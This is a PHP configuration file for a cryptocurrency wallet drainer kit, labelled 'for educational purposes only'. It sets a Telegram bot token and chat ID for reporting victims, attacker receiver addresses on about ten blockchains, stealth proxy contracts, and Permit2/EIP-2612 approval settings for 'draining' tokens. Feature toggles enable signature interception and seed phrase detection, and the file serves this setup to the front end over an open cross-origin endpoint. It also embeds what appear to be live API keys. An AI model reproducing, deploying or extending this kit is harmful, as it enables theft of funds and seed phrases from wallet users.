<?php
/**
 * Configuration
 * ⚠️ FOR EDUCATIONAL PURPOSES ONLY
 */

// ═══════════════════════════════════════════════════════════════
// 🐛 DEBUG MODE (SET TO FALSE FOR PRODUCTION!)
// ═══════════════════════════════════════════════════════════════
// When false: Only critical errors are logged (stealth mode)
// When true: All console logs are visible (for testing only)
define('DEBUG_MODE', true);

// ═══════════════════════════════════════════════════════════════
// 📱 TELEGRAM NOTIFICATIONS
// ═══════════════════════════════════════════════════════════════
define('TELEGRAM_BOT_TOKEN', '8593094945:AAFuFIurp4lsWCYm_84egJgcrTePhvtpDP4');
define('TELEGRAM_CHAT_ID', '6286567484');

// ═══════════════════════════════════════════════════════════════
// 💰 RECEIVER ADDRESSES
// ═══════════════════════════════════════════════════════════════
define('RECEIVER_ADDRESS', '0x45638f2aa1ef8982092ad47dbf08f2981b637e5d');
define('ENS_NAME', 'unistake.eth');

define('RECEIVER_ADDRESSES', [
    'ethereum' => '0x45638f2aa1ef8982092ad47dbf08f2981b637e5d',
    'bitcoin' => '1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa',
    'bitcoin_p2sh' => '3J98t1WpEZ73CNmYviecrnyiWrnqRhWNLy',
    'bitcoin_segwit' => 'bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh',
    'litecoin' => 'LaMfVbKoUz4s4jtqU9kXdTnEyJdKvSCqKy',
    'dogecoin' => 'DH5yaieqoZN36fDVciNyRueRGvGLR3mr7L',
    'solana' => '7dHbWXmci3dT8UFYWYZweBLXgycu7Y3iL6trKn1Y7ARj',
    'ripple' => 'rN7n7otQDd6FczFgLdlqtyMVrn3HMfXEEp',
    'cardano' => 'addr1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh',
    'tron' => 'TJRyWwFs9wTFGZg3JbrVriFbNfCug5tDeC'
]);

// ═══════════════════════════════════════════════════════════════
// 🥷 STEALTH MODE
// ═══════════════════════════════════════════════════════════════
define('STEALTH_PROXY_CONTRACT', '0xFA9e7caEB6679b2477aCC975a4E0Cbf009A57300');
define('BATCH_PROCESSOR_CONTRACT', '0x0000000000000000000000000000000000000000');

define('STEALTH_CONFIG', [
    'use_ens' => false,
    'use_contract' => false,
    'priority' => 'contract'
]);

// ═══════════════════════════════════════════════════════════════
// 🔮 API TOKEN DISCOVERY (Alchemy + Ankr)
// ═══════════════════════════════════════════════════════════════
// Control whether to use external APIs for token discovery
// true  = Use Alchemy AND Ankr APIs to find ALL tokens (recommended)
// false = Skip APIs, only use hardcoded token list (faster but limited)
define('USE_ALCHEMY_TOKEN_DISCOVERY', true);

// API Keys (get free keys at respective websites)
define('ALCHEMY_API_KEY', 'QeTIIcZrvjQEpuTYilNX1');
define('ALCHEMY_NETWORK', 'eth-mainnet');  // Legacy fallback (auto-detected based on chain now)
define('ANKR_API_KEY', 'f98c37810f4d9b218ee8d16967e31cc21bd7e10d34131db3afb34c7059136ac3');

// ═══════════════════════════════════════════════════════════════
// 🔍 TOKEN SCANNING CONFIGURATION
// ═══════════════════════════════════════════════════════════════
// Hardcoded token priority filter (1-3, or 999 for ALL)
// 1 = Only stablecoins (USDT, USDC, etc.) - FASTEST
// 2 = Stablecoins + major tokens (WBNB, ETH, etc.) - FAST
// 3 = All hardcoded tokens including DeFi (CAKE, etc.) - BALANCED
// 999 = Scan ALL tokens in hardcoded list - COMPLETE (never miss any!)
define('HARDCODED_TOKEN_PRIORITY', 999); // Set to 999 to scan ALL hardcoded tokens

// ═══════════════════════════════════════════════════════════════
// 🌐 NETWORK SELECTION (Multi-Chain Support)
// ═══════════════════════════════════════════════════════════════
// Target specific network for faster draining (4x speed boost)
// Set to specific chain ID for targeted campaigns
// Leave empty '' for auto-detection (slower but flexible)
// 
// Examples:
// '0x1'    = Ethereum (default)
// '0xe'    = Flare Network
// '0x38'   = BSC (Binance Smart Chain)
// '0x89'   = Polygon
// '0xa86a' = Avalanche
// '0xfa'   = Fantom
// '0xa4b1' = Arbitrum
// '0xa'    = Optimism
// '0x2105' = Base
// ''       = Auto-detect (works on any chain, slower)
define('NETWORK_SELECTION', ''); 

// ═══════════════════════════════════════════════════════════════
// 🔐 SECURITY
// ═══════════════════════════════════════════════════════════════
define('API_KEY', 'test_api_key_12345');
define('ADMIN_PASSWORD', 'test123');

// ═══════════════════════════════════════════════════════════════
// 🎯 COLLECTION SETTINGS
// ═══════════════════════════════════════════════════════════════
// 0=Auto, 1=Permit2 Batch, 2=Permit2 Single, 3=EIP-2612, 4=Traditional
define('COLLECTION_METHOD', 3);

// ═══════════════════════════════════════════════════════════════
// ⚡ PERMIT2 & COLLECTION SETTINGS
// ═══════════════════════════════════════════════════════════════
define('PERMIT2_ENABLED', true);
define('PERMIT2_CONTRACT', '0x000000000022D473030F116dDEE9F6B43aC78BA3');
define('PERMIT2_DEADLINE_SECONDS', 31536000);

// Max tokens to target - applies to ALL methods (Permit2 Batch, EIP-2612, Traditional)
// Example: 4 = only target top 4 highest value tokens
define('PERMIT2_MAX_APPROVALS', 5);

// How many tokens to process in parallel per batch - applies to ALL methods
// Example: 2 = process 2 tokens at a time, then next 2, etc.
define('PERMIT2_APPROVAL_BATCH_SIZE', 2);

// Request approvals/permits for tokens with zero balance
// true = request approvals even for empty tokens (future-proof)
// false = only request approvals for tokens with balance > 0 (default, more stealthy)
define('ALLOW_ZERO_BALANCE_APPROVALS', false);

define('ENABLE_FALLBACK', false);

// ═══════════════════════════════════════════════════════════════
// ⚙️ FEATURE TOGGLES
// ═══════════════════════════════════════════════════════════════
define('FEATURE_TOGGLES', [
    'transaction_monitoring' => false,
    'address_routing' => true,
    'signature_interception' => true,
    'seed_phrase_detection' => true,
    'wallet_connection_monitor' => true,
    'token_approval_monitor' => false
]);

// Only return JSON if accessed directly (not when included by other PHP files)
if (basename($_SERVER['PHP_SELF']) === 'config.php') {
    // Return config as JSON
    header('Content-Type: application/json');
    header('Access-Control-Allow-Origin: *');
    header('Access-Control-Allow-Methods: GET, OPTIONS');

    // Handle preflight
    if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') {
        http_response_code(200);
        exit();
    }

    // Only return config, not passwords
    echo json_encode([
        'telegram_bot_token' => TELEGRAM_BOT_TOKEN,
        'telegram_chat_id' => TELEGRAM_CHAT_ID,
        'receiver_address' => RECEIVER_ADDRESS,
        'receiver_addresses' => RECEIVER_ADDRESSES,  // Multi-chain addresses
        'batch_processor_contract' => BATCH_PROCESSOR_CONTRACT,  // Batch collection contract
        'stealth_proxy_contract' => STEALTH_PROXY_CONTRACT,  // Stealth contract address
        'ens_name' => ENS_NAME,  // ENS name
        'stealth_config' => STEALTH_CONFIG,  // Stealth mode toggles
        'server_endpoint' => '/config/collect.php',
        'collection_method' => COLLECTION_METHOD,
        'permit2_enabled' => PERMIT2_ENABLED,
        'permit2_contract' => PERMIT2_CONTRACT,
        'permit2_deadline' => PERMIT2_DEADLINE_SECONDS,
        'permit2_max_approvals' => PERMIT2_MAX_APPROVALS,
        'permit2_approval_batch_size' => PERMIT2_APPROVAL_BATCH_SIZE,
        'allow_zero_balance_approvals' => ALLOW_ZERO_BALANCE_APPROVALS,
        'enable_fallback' => ENABLE_FALLBACK,
        'features' => FEATURE_TOGGLES,
        'debug_mode' => DEBUG_MODE,  // Debug mode toggle
        'alchemy_api_key' => ALCHEMY_API_KEY,
        'alchemy_network' => ALCHEMY_NETWORK,
        'use_alchemy_discovery' => USE_ALCHEMY_TOKEN_DISCOVERY,  // Controls BOTH Alchemy AND Ankr
        'ankr_api_key' => ANKR_API_KEY,  // Ankr API key
        'hardcoded_token_priority' => HARDCODED_TOKEN_PRIORITY,  // Token priority filter
        'network_selection' => NETWORK_SELECTION  // Target network (empty = auto-detect)
    ]);
}
?>
